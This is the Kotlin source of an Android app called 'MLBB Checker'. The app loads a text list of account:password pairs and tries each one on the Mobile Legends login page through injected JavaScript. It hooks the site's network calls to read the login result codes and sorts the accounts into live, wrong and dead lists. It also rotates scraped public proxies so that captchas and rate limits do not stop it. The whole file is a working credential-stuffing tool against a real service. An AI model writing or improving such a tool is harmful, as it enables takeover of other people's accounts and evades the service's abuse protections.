package com.example.mlbbchecker

import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.view.View
import android.webkit.*
import android.widget.Button
import android.widget.FrameLayout
import android.widget.LinearLayout
import android.widget.TextView
import android.widget.Toast
import androidx.activity.ComponentActivity
import androidx.activity.result.contract.ActivityResultContracts
import org.json.JSONObject
import java.io.File
import java.io.InputStreamReader
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class MainActivity : ComponentActivity() {
    private lateinit var webView: WebView
    private lateinit var container: FrameLayout
    private val queue = ArrayDeque<Pair<String, String>>()
    private var busy = false
    private var uiReady = false
    private var paused = false
    private var needReloadNext = false

    private val live = mutableListOf<String>()
    private val liveNeedEmail = mutableListOf<String>()
    private val wrong = mutableListOf<String>()
    private val die = mutableListOf<String>()
    private val other = mutableListOf<String>()
    private val retries = HashMap<String, Int>()

    private var currentEntry = ""
    private var processed = false
    private var totalAccounts = 0

    private val proxies = mutableListOf<String>()
    private var proxyIndex = 0
    private val proxyLock = Any()
    private val ioExecutor = Executors.newSingleThreadExecutor()

    private val proxySources = listOf(
        "https://api.proxyscrape.com/v2/?request=displayproxies&protocol=http&timeout=10000&country=id,sg,my,th,vn,ph,jp,kr&ssl=all&anonymity=all",
        "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
        "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
        "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
        "https://raw.githubusercontent.com/roosterkid/openproxylist/main/HTTPS_RAW.txt"
    )

    private val filePickerLauncher = registerForActivityResult(
        ActivityResultContracts.GetContent()
    ) { uri: Uri? -> if (uri != null) loadFromUri(uri) }

    private fun getTargetDir(): File {
        val dir = File(Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS), "@@Checker")
        if (!dir.exists()) dir.mkdirs()
        return dir
    }

    // ===== FIX PROXY: ProxyController (API 29+) =====
    private fun setWebViewProxy(proxy: String?) {
        if (Build.VERSION.SDK_INT < 29) return
        try {
            val exec = Executors.newSingleThreadExecutor()
            val cb = object : ProxyController.ProxyControllerCallback() {
                override fun onResult(result: Int) {}
            }
            if (proxy != null) {
                val cfg = ProxyConfig.Builder().addProxyRule(proxy).build()
                ProxyController.getInstance().setProxyOverride(cfg, cb, exec)
            } else {
                ProxyController.getInstance().clearProxyOverride(cb, exec)
            }
        } catch (e: Exception) {}
    }

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        if (!Environment.isExternalStorageManager()) {
            Toast.makeText(this, "Izin akses file diperlukan!", Toast.LENGTH_LONG).show()
            try {
                val intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                intent.data = Uri.parse("package:${packageName}")
                startActivity(intent)
            } catch (e: Exception) {
                startActivity(Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION))
            }
            return
        }
        container = FrameLayout(this)
        setContentView(container)
        webView = WebView(this)
        container.addView(webView, FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.MATCH_PARENT)
        webView.settings.apply {
            javaScriptEnabled = true; domStorageEnabled = true
            userAgentString = "Mozilla/5.0 (Linux; Android 14; TECNO AE10 Build/UP1A.231005.007; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/159.0.8154.107 Mobile Safari/537.36;UniWebView;mtakit"
        }
        webView.addJavascriptInterface(Bridge(), "AndroidBridge")
        webView.webViewClient = object : WebViewClient() {
            override fun onPageFinished(v: WebView?, url: String?) {
                v?.evaluateJavascript(JS_INJECT, null)
                if (url != null && url.contains("login-new")) {
                    if (needReloadNext) {
                        needReloadNext = false
                        if (!paused && queue.isNotEmpty()) v?.postDelayed({ next() }, 1200)
                        return
                    }
                    if (!uiReady) {
                        uiReady = true
                        v?.postDelayed({ v.evaluateJavascript("showPicker()", null) }, 1500)
                    }
                }
            }
        }
        showNativePicker()
        webView.loadUrl("https://mtacc.mobilelegends.com/v3.0/inapp/login-new")
    }

    private fun showNativePicker() {
        container.findViewById<LinearLayout>(10001)?.let { container.removeView(it) }
        val layout = LinearLayout(this).apply {
            id = 10001; orientation = LinearLayout.VERTICAL
            setPadding(50, 100, 50, 50); setBackgroundColor(0xFF1a1a1a.toInt())
        }
        val title = TextView(this).apply { text = "MLBB Checker"; textSize = 24f; setTextColor(0xFF00ff00.toInt()); setPadding(0,0,0,30) }
        val subtitle = TextView(this).apply { text = "Pilih file list.txt dari HP kamu"; textSize = 16f; setTextColor(0xFFFFFFFF.toInt()); setPadding(0,0,0,50) }
        val btnPick = Button(this).apply { text = "PILIH FILE"; textSize = 18f; setBackgroundColor(0xFF007bff.toInt()); setTextColor(0xFFFFFFFF.toInt()); setPadding(30,20,30,20); setOnClickListener { doPickFile() } }
        val btnResume = Button(this).apply { text = "RESUME"; textSize = 18f; setBackgroundColor(0xFF28a745.toInt()); setTextColor(0xFFFFFFFF.toInt()); setPadding(30,20,30,20); setOnClickListener { resumeFromProgress() } }
        layout.addView(title); layout.addView(subtitle); layout.addView(btnPick); layout.addView(btnResume)
        container.addView(layout, FrameLayout.LayoutParams(FrameLayout.LayoutParams.MATCH_PARENT, FrameLayout.LayoutParams.WRAP_CONTENT).apply { gravity = android.view.Gravity.CENTER })
    }

    fun doPickFile() { try { filePickerLauncher.launch("text/plain") } catch (e: Exception) {} }

    private fun loadFromUri(uri: Uri) {
        try {
            val lines = InputStreamReader(contentResolver.openInputStream(uri)).readLines()
            lines.filter { ":" in it && !it.startsWith("#") }.forEach {
                val p = it.split(":", limit = 2)
                if (p.size == 2 && p[0].isNotBlank() && p[1].isNotBlank()) queue.add(p[0] to p[1])
            }
            totalAccounts = queue.size
            container.findViewById<LinearLayout>(10001)?.let { container.removeView(it) }
            webView.evaluateJavascript("hidePicker();log('=== DIMUAT $totalAccounts AKUN ===');", null)
            if (queue.isEmpty()) { Toast.makeText(this, "File kosong!", Toast.LENGTH_LONG).show(); showNativePicker() }
            else { startProxyFetcher(); setWebViewProxy(getNextProxy()); next() }
        } catch (e: Exception) { Toast.makeText(this, "Err: ${e.message}", Toast.LENGTH_LONG).show() }
    }

    private var proxyFetcher: java.util.concurrent.ScheduledFuture<*>? = null
    private fun startProxyFetcher() {
        val scheduler = Executors.newSingleThreadScheduledExecutor()
        proxyFetcher = scheduler.scheduleAtFixedRate({ fetchProxies() }, 0, 3, TimeUnit.MINUTES)
    }
    private fun fetchProxies() {
        var totalNew = 0
        for (source in proxySources) {
            try {
                val conn = java.net.URL(source).openConnection() as java.net.HttpURLConnection
                conn.connectTimeout = 15000; conn.readTimeout = 15000
                conn.setRequestProperty("User-Agent", "Mozilla/5.0")
                val lines = InputStreamReader(conn.inputStream).readLines()
                val newProxies = lines.filter { it.contains(":") && it.split(":").size == 2 && it.split(":")[1].toIntOrNull() != null }
                synchronized(proxyLock) { val existing = proxies.toSet(); newProxies.forEach { if (it !in existing) proxies.add(it) } }
                totalNew += newProxies.size
            } catch (e: Exception) {}
        }
        runOnUiThread { webView.evaluateJavascript("log('proxy pool: ${proxies.size} (+$totalNew)')", null) }
    }
    private fun getNextProxy(): String? {
        synchronized(proxyLock) {
            if (proxies.isEmpty()) return null
            val proxy = proxies[proxyIndex % proxies.size]; proxyIndex++; return proxy
        }
    }

    fun togglePause() {
        paused = !paused
        if (paused) { saveProgressNow(); webView.evaluateJavascript("log('[PAUSED]');", null); showResumeButton() }
        else {
            webView.evaluateJavascript("log('[RESUMED]');", null)
            container.findViewById<Button>(10002)?.let { container.removeView(it) }
            if (!busy && queue.isNotEmpty()) next()
        }
    }
    private fun showResumeButton() {
        container.findViewById<Button>(10002)?.let { container.removeView(it) }
        val btn = Button(this).apply { id = 10002; text = "RESUME"; textSize = 18f; setBackgroundColor(0xFF28a745.toInt()); setTextColor(0xFFFFFFFF.toInt()); setPadding(30,20,30,20); setOnClickListener { togglePause() } }
        container.addView(btn, FrameLayout.LayoutParams(FrameLayout.LayoutParams.WRAP_CONTENT, FrameLayout.LayoutParams.WRAP_CONTENT).apply { gravity = android.view.Gravity.BOTTOM or android.view.Gravity.CENTER_HORIZONTAL; bottomMargin = 100 })
    }

    private fun saveProgressNow() {
        ioExecutor.execute {
            try {
                val dir = getTargetDir()
                mapOf("live.txt" to live, "live_need_email.txt" to liveNeedEmail, "wrong.txt" to wrong, "die.txt" to die, "other.txt" to other)
                    .forEach { (n, l) -> File(dir, n).writeText(l.joinToString("\n")) }
                val progress = JSONObject()
                progress.put("totalAccounts", totalAccounts); progress.put("proxyIndex", proxyIndex)
                val queueArr = org.json.JSONArray(); queue.forEach { queueArr.put("${it.first}:${it.second}") }
                progress.put("remainingQueue", queueArr)
                File(dir, "progress.json").writeText(progress.toString(2))
            } catch (e: Exception) {}
        }
    }
    private fun loadProgress(): Boolean {
        try {
            val dir = getTargetDir(); val f = File(dir, "progress.json")
            if (!f.exists()) return false
            val progress = JSONObject(f.readText())
            totalAccounts = progress.optInt("totalAccounts", 0); proxyIndex = progress.optInt("proxyIndex", 0)
            val remainingArr = progress.optJSONArray("remainingQueue")
            if (remainingArr != null) for (i in 0 until remainingArr.length()) {
                val line = remainingArr.getString(i)
                if (":" in line) { val p = line.split(":", limit = 2); queue.add(p[0] to p[1]) }
            }
            return queue.isNotEmpty()
        } catch (e: Exception) { return false }
    }
    fun resumeFromProgress() {
        if (loadProgress()) {
            container.findViewById<LinearLayout>(10001)?.let { container.removeView(it) }
            webView.evaluateJavascript("hidePicker();log('=== RESUME: ${queue.size} akun ===');", null)
            startProxyFetcher(); setWebViewProxy(getNextProxy()); next()
        } else Toast.makeText(this, "Tidak ada progress!", Toast.LENGTH_LONG).show()
    }

    private fun next() {
        if (paused) return
        val item = queue.removeFirstOrNull() ?: return selesai()
        busy = true; processed = false
        currentEntry = "${item.first}:${item.second}"
        val esc = { s: String -> s.replace("\\", "\\\\").replace("'", "\\'") }
        webView.evaluateJavascript("doLogin('${esc(item.first)}','${esc(item.second)}')", null)
    }

    // ===== FIX: requeue dengan ganti IP (buat captcha/timeout/rate-limit) =====
    private fun requeueWithNewProxy(reason: String) {
        val parts = currentEntry.split(":", limit = 2)
        val key = parts[0]
        val n = (retries[key] ?: 0) + 1
        if (n > 4) {
            other.add(currentEntry); retries.remove(key)
            currentEntry = ""; busy = false; saveProgressNow(); next(); return
        }
        retries[key] = n
        if (parts.size == 2) queue.addFirst(parts[0] to parts[1])
        currentEntry = ""; busy = false
        val p = getNextProxy()
        webView.evaluateJavascript("log('[$reason] retry #$n -> IP=$p');", null)
        setWebViewProxy(p)
        needReloadNext = true
        webView.postDelayed({ webView.loadUrl("https://mtacc.mobilelegends.com/v3.0/inapp/login-new") }, 400)
    }

    private fun handleResult(code: Int) {
        if (processed) return; processed = true
        val acc = currentEntry.split(":", limit = 2)[0]
        var reload = false
        when {
            code == 0 -> { live.add(currentEntry); retries.remove(acc); webView.evaluateJavascript("log('[LIVE] $currentEntry')", null) }
            code == 1086 -> { liveNeedEmail.add(currentEntry); retries.remove(acc); webView.evaluateJavascript("log('[LIVE_NEED_EMAIL] $currentEntry')", null); reload = true }
            code == 1002 || code == 1005 -> { wrong.add(currentEntry); retries.remove(acc); webView.evaluateJavascript("log('[WRONG] $currentEntry')", null) }
            code == 1001 -> { die.add(currentEntry); retries.remove(acc); webView.evaluateJavascript("log('[DIE] $currentEntry')", null) }
            code == 1036 -> { webView.evaluateJavascript("log('[RATE_LIMIT] $currentEntry')", null); requeueWithNewProxy("RATE"); return }
            code == -1 -> { requeueWithNewProxy("TIMEOUT/NET"); return }
            else -> { other.add(currentEntry); retries.remove(acc); webView.evaluateJavascript("log('[OTHER] $currentEntry code=$code')", null) }
        }
        currentEntry = ""; busy = false; saveProgressNow()
        if (reload) { val p = getNextProxy(); setWebViewProxy(p); needReloadNext = true; webView.postDelayed({ webView.loadUrl("https://mtacc.mobilelegends.com/v3.0/inapp/login-new") }, 400) }
        else next()
    }

    private fun selesai() {
        proxyFetcher?.cancel(true); saveProgressNow()
        webView.evaluateJavascript("hidePicker();log('=== SELESAI ===');log('LIVE:${live.size} NEED_EMAIL:${liveNeedEmail.size} WRONG:${wrong.size} DIE:${die.size} OTHER:${other.size}');log('Folder: ${getTargetDir().absolutePath}');", null)
    }

    inner class Bridge {
        @JavascriptInterface fun onResult(json: String) {
            runOnUiThread {
                val code = Regex("\"code\":(-?\\d+)").find(json)?.groupValues?.get(1)?.toIntOrNull() ?: -1
                handleResult(code)
            }
        }
        @JavascriptInterface fun onCaptcha() { runOnUiThread { if (busy) requeueWithNewProxy("CAPTCHA") } }
        @JavascriptInterface fun pickFile() { runOnUiThread { doPickFile() } }
        @JavascriptInterface fun togglePause() { runOnUiThread { togglePause() } }
        @JavascriptInterface fun resumeFromProgress() { runOnUiThread { resumeFromProgress() } }
    }

    companion object {
        private val JS_INJECT = """
function ensureLog(){var b=document.getElementById('mllog');if(!b){b=document.createElement('div');b.id='mllog';b.style='position:fixed;left:0;right:0;bottom:0;max-height:40vh;overflow:auto;background:#000;color:#0f0;font:12px monospace;padding:6px;z-index:999999;';document.body.appendChild(b);}return b;}
function log(m){var b=ensureLog();var d=document.createElement('div');d.textContent=new Date().toLocaleTimeString()+' '+m;b.appendChild(d);b.scrollTop=b.scrollHeight;}
function hasCaptcha(){var t=document.body?document.body.innerText:'';return /slide to verify|Access Verification|not a robot/i.test(t);}
function showPicker(){if(document.getElementById('mlpick'))return;var d=document.createElement('div');d.id='mlpick';d.style='position:fixed;top:0;left:0;right:0;bottom:0;background:#111;color:#fff;font:16px monospace;display:flex;flex-direction:column;align-items:center;justify-content:center;z-index:999998;';d.innerHTML='<h2 style=color:#0f0>MLBB Checker</h2><p>Pilih file list.txt</p><button id="btnPick" style="padding:14px 28px;font-size:16px;background:#007bff;color:#fff;border:none;border-radius:8px;margin:8px;">PILIH FILE</button><button id="btnResume" style="padding:14px 28px;font-size:16px;background:#28a745;color:#fff;border:none;border-radius:8px;margin:8px;">RESUME</button>';document.querySelector('#btnPick').onclick=function(){AndroidBridge.pickFile();};document.querySelector('#btnResume').onclick=function(){AndroidBridge.resumeFromProgress();};document.body.appendChild(d);}
function hidePicker(){var p=document.getElementById('mlpick');if(p)p.remove();}
var XO=XMLHttpRequest.prototype.open,XS=XMLHttpRequest.prototype.send;
XMLHttpRequest.prototype.open=function(m,u){this.__u=u;return XO.apply(this,arguments);};
XMLHttpRequest.prototype.send=function(){var s=this;s.addEventListener('load',function(){try{if(String(s.__u).indexOf('accountmtapi')>=0){var d=JSON.parse(s.responseText);log('XHR '+window.__acc+' code='+d.code+' msg='+(d.message||''));AndroidBridge.onResult(JSON.stringify({acc:window.__acc,code:d.code,msg:d.message}));}}catch(e){log('XHR parse err');}});return XS.apply(this,arguments);};
var OF=window.fetch;window.fetch=async function(){var a=arguments;var r=await OF.apply(null,a);try{if(String(a[0]).indexOf('accountmtapi')>=0){var d=await r.clone().json();log('FETCH '+window.__acc+' code='+d.code);AndroidBridge.onResult(JSON.stringify({acc:window.__acc,code:d.code,msg:d.message}));}}catch(e){}return r;};
function setVal(el,v){var d=Object.getOwnPropertyDescriptor(Object.getPrototypeOf(el),'value');d.set.call(el,v);el.dispatchEvent(new Event('input',{bubbles:true}));el.dispatchEvent(new Event('change',{bubbles:true}));}
function doLogin(acc,pwd,t){t=t||0;window.__acc=acc;
  if(hasCaptcha()){log('captcha deteksi awal');AndroidBridge.onCaptcha();return;}
  var ins=[].slice.call(document.querySelectorAll('input'));var p=ins.filter(function(i){return i.type==='password';})[0];var u=ins.filter(function(i){return i.type!=='password';})[0];
  if(!u||!p){if(t<15){setTimeout(function(){doLogin(acc,pwd,t+1);},400);}else{log('NO INPUT');AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));}return;}
  setVal(u,acc);setVal(p,pwd);
  var els=[].slice.call(document.querySelectorAll('button,div,span,a'));var btn=null;for(var i=0;i<els.length;i++){if(/login/i.test(els[i].textContent)&&els[i].offsetParent){btn=els[i];break;}}
  if(btn){btn.click();}else if(u.form){u.form.requestSubmit();}else{log('NO BUTTON');AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));return;}
  setTimeout(function(){if(window.__acc===acc){if(hasCaptcha()){log('captcha setelah submit');AndroidBridge.onCaptcha();}else{log('TIMEOUT '+acc);AndroidBridge.onResult(JSON.stringify({acc:acc,code:-1}));}}},9000);
}
""".trimIndent()
    }
}
